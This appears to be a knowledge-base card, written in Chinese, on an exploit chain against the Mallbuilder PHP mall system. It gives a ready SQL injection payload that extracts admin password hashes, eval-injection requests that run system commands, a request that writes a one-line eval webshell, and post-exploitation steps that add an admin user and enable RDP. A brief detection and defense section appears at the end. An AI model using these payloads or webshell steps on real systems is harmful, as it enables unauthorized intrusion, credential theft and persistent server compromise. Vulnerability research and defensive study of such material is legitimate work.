---
id: web-php-rce-mallbuilder-module-translations-eval-mod-injection
title: Mallbuilder 后台 module_translations.php mod 参数 eval 注入命令执行：strtoupper 约束下 system/file_put_contents 写马
type: scenario
domain: web
path: web/php/rce
technique: mallbuilder-module-translations-eval-injection
tags:
- php
- mallbuilder
- eval
- code-injection
- rce
- source-audit
- webshell
- sqli
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1218
  verified_at: '2026-12-14T05:35:12+08:00'
  notes: 已对照原文全文与 16 张图片核对：cate_show_ajax catid 报错注入取 user/password 哈希与 flag、module_translations.php mod 参数 eval 拼接与 strtoupper 约束、system whoami/dir/type flag.php 回显、file_put_contents 数字命名写马、Cknife 加用户开 3389 与 RDP 读 flag 均一致；EarthWorm 部分已有卡覆盖未建卡合理；原文未给版本区间故 affected_versions 省略；未复跑
url: /docs/web/php/rce/web-php-rce-mallbuilder-module-translations-eval-mod-injection/
draft: false
kb_aliases:
- Mallbuilder eval 注入
- module_translations.php
- mod 参数注入
- strtoupper eval 绕过
- Mallbuilder SQL 注入
---

## 一句话结论

Mallbuilder 后台 `admin/module_translations.php` 在空 POST 分支把 `$_GET['mod']` 直接拼进 `@eval('$l =$_LANG_MOD_'.strtoupper($_GET['mod']).';')`，`mod` 传 `;system('whoami')` 即可命令执行；注入代码先经 `strtoupper`，字符串常量会被转大写（Windows 目标大小写不敏感，函数名本身也不区分大小写）。配合前台 `/cate_show_ajax.php` 的 `catid` 报错注入获取管理员哈希登录后台，可形成未授权到 RCE 的完整链。

## 原理

- **前台入口（SQL 注入取管理员）**：`/cate_show_ajax.php?oper=ajax&call=get_cate` 的 POST 参数 `catid` 进入 `select cat from mallbuilder_product_cat where catid in(...)`；用 MySQL 报错注入 `catid=1) and EXP(~(SELECT*FROM(SElect user FROM mallbuilder_admin)a limit 0,1))#`，`EXP()` 溢出把子查询结果带进 `DOUBLE value is out of range in 'exp(~((select ...)))'` 错误回显。换成 `password`/`flag` 列即可取出管理员哈希与靶标数据。
- **后台 eval 注入**：`admin/module_translations.php` 先 `include_once("auth.php")` 校验管理员登录，然后在 `if(empty($_POST))` 分支执行 `@include_once($config['webroot'].'/module/'.$_GET['mod'].'/lang/...')` 与 `@eval('$l =$_LANG_MOD_'.strtoupper($_GET['mod']).';')`——`mod` 未做白名单，直接拼接进 eval 语句。
- **利用构造**：`mod=;system('whoami')` 使 eval 代码变为 `$l =$_LANG_MOD_;SYSTEM('WHOAMI');`（strtoupper 只影响大小写，PHP 函数名/关键字大小写不敏感，仍可执行）；`system` 回显命令结果。
- **strtoupper 约束**：注入片段整体转大写，字符串字面量（文件名、路径、命令参数）会变大写；Windows 文件系统与 PHP 函数名不区分大小写，故 `FILE_PUT_CONTENTS('1.PHP', ...)` 仍落地为可访问的 `1.php`；Linux 目标需避免依赖大小写的字符串（原文环境为 Windows + Apache/PHP）。
- **写马**：`mod=;file_put_contents('1.php','<?php @eval($_POST[1]);?>')` 在 Web 目录写入一句话（原文用数字命名 1.php 规避大写文件名影响），用菜刀连接后进入终端做后续操作。
- **为什么成立**：后台功能把用户可控参数拼进 eval，等于把"翻译模块名"当作 PHP 代码执行；auth 只挡未登录访问，不挡已登录管理员/被钓鱼的管理员会话。

## 触发条件

- 目标运行 Mallbuilder 商城系统（PHP），后台 `/admin/module_translations.php` 可访问。
- 已具备后台管理员会话（如通过前台 `cate_show_ajax.php` 报错注入获取哈希并破解，或弱口令/会话劫持）。
- Web 目录可写（写马）或至少命令回显可用。
- 原文环境为 Windows（Apache + PHP），strtoupper 造成的大小写问题被文件系统不敏感特性抵消。

## 利用步骤

1. 前台报错注入取管理员凭据：`POST /cate_show_ajax.php?oper=ajax&call=get_cate`，`catid=12313213131313113) and EXP(~(SELECT*FROM(SElect user FROM mallbuilder_admin)a limit 0,1))#`，再换 `password` 列取哈希并破解（原文 md5 破解得到 `mall123!@#`）。
2. 登录后台，访问 `/admin/module_translations.php?mod=;system('whoami')` 验证命令执行（回显 `nt authority\system`）。
3. `mod=;system('dir')` 定位 `flag.php`，`mod=;system('type flag.php')` 读取（Windows 大小写不敏感）。
4. 写一句话：`mod=;file_put_contents('1.php','<?php @eval($_POST[1]);?>')`，用菜刀/蚁剑连接（文件名经 strtoupper 变大写，Windows 下仍可访问）。
5. 通过 webshell 终端做 Windows 后渗透：`net user` 加管理员、`reg add ... fDenyTSConnections /d 0` 开 3389、mstsc 登录读文件等（标准步骤）。

## PoC

```http
POST /cate_show_ajax.php?oper=ajax&call=get_cate HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

catid=12313213131313113) and EXP(~(SELECT*FROM(SElect user FROM mallbuilder_admin)a limit 0,1))#
```

```http
GET /admin/module_translations.php?mod=;system('whoami') HTTP/1.1
Host: target
Cookie: <管理员会话>
```

```http
GET /admin/module_translations.php?mod=;file_put_contents('1.php','<?php @eval($_POST[1]);?>') HTTP/1.1
Host: target
Cookie: <管理员会话>
```

报错注入回显形如：`DOUBLE value is out of range in 'exp(~((select 'admin' from dual limit 0,1)))'`；`system('whoami')` 回显 `nt authority\system`（原文截图）。

## 变体与关联

- 同类"后台语言/翻译模块把参数拼进 eval"的代码执行见 [[web-php-rce-cmseasy-getform-template-placeholder-eval]]、[[web-php-eoffice-lang-trans-save-traversal-php-file-overwrite]]（不同产品的相近功能面）。
- strtoupper 约束的绕过思路：使用大小写不敏感的函数名/关键字；字符串常量避开大小写敏感场景（数字文件名、Windows 路径）；Linux 目标可改用 `chr()`/变量函数等方式规避。
- 原文后续内网横向用 EarthWorm `rcsocks`/`rssocks` + Proxifier 全局代理，已有卡 [[pentest-lateral-movement-earthworm-socks5-forward-reverse-cascade]] 覆盖。
- 前台 `EXP(~(SELECT*FROM(...)))` 为通用 MySQL 报错注入原语，可按目标列替换取数。

## 检测与防御

- 防御：升级/修补 Mallbuilder；后台 `module_translations.php` 对 `mod` 做模块名白名单，移除 eval/动态 include；PHP 以低权限用户运行、Web 目录禁写可执行脚本；WAF 拦截 `system(`、`file_put_contents`、`EXP(~` 等特征。
- 检测：`module_translations.php` 请求的 `mod` 含 `;`、括号与函数调用；Web 目录出现异常新增 PHP 文件；前台 `catid` 参数含 `EXP(~`/`extractvalue`/`updatexml` 报错注入特征；后台登录后紧接命令执行与写文件行为。
